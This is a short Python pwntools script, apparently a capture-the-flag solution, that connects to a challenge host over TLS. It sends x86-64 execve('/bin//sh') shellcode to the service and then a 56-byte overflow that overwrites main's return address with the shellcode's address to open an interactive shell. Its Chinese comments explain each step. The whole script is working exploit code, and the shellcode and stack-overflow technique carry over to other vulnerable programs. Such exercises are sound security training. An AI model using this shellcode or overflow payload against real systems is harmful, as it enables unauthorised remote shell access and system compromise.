from pwn import *

context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'debug'

host = 'f7mp7m3bqknkbn5wlli2ny3f4q.env.ctf2.wetolink.com'
port = 9997
io = remote(host, port, ssl=True, sni=host)
shellcode = bytes.fromhex(
    '4831f6'                # xor rsi, rsi
    '56'                    # push rsi
    '48bf2f62696e2f2f7368'  # mov rdi, "/bin//sh"
    '57'                    # push rdi
    '54'                    # push rsp
    '5f'                    # pop rdi
    '6a3b'                  # push 0x3b
    '58'                    # pop rax
    '99'                    # cdq
    '0f05'                  # syscall
)



# 第一次输入：把 shellcode 写入 0x233000
io.sendlineafter(b'gift for me?', shellcode)

# 第二次输入：覆盖 main 的返回地址
payload = b'A' * 56 + p64(0x233000)
io.sendlineafter(b'Anything else?', payload)

io.interactive()